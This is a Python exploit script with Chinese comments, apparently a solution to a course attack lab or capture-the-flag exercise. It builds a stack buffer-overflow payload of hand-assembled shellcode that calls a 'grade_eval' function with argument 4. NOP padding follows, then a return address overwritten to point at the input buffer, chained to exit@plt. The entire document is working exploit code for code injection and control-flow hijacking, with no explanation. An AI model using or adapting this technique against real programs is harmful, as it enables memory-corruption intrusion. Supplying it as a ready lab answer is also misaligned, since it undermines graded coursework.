import struct
import sys

EXPRESSION = 0x721000800FD0   # input() 的 expression，即 $rbp-0x10
GRADE_EVAL = 0x401A87         # grade_eval(4)
EXIT_PLT = 0x401880           # exit@plt


def p32(value):
    return struct.pack("<I", value)


def p64(value):
    return struct.pack("<Q", value)


# push 4 ; pop rdi ; push grade_eval ; ret
# 不能用 call rel32：0x7210... 与 0x401a87 相距太远
shellcode = b"\x6a\x04"                   # push 4
shellcode += b"\x5f"                      # pop  rdi
shellcode += b"\x68" + p32(GRADE_EVAL)    # push 0x401a87
shellcode += b"\xc3"                      # ret

payload = shellcode
payload += b"\x90" * (24 - len(shellcode))   # 填充到 saved rip
payload += p64(EXPRESSION)                   # -> shellcode 起点
payload += p64(EXIT_PLT)                     # -> exit@plt
payload += b"\n"

sys.stdout.buffer.write(payload)
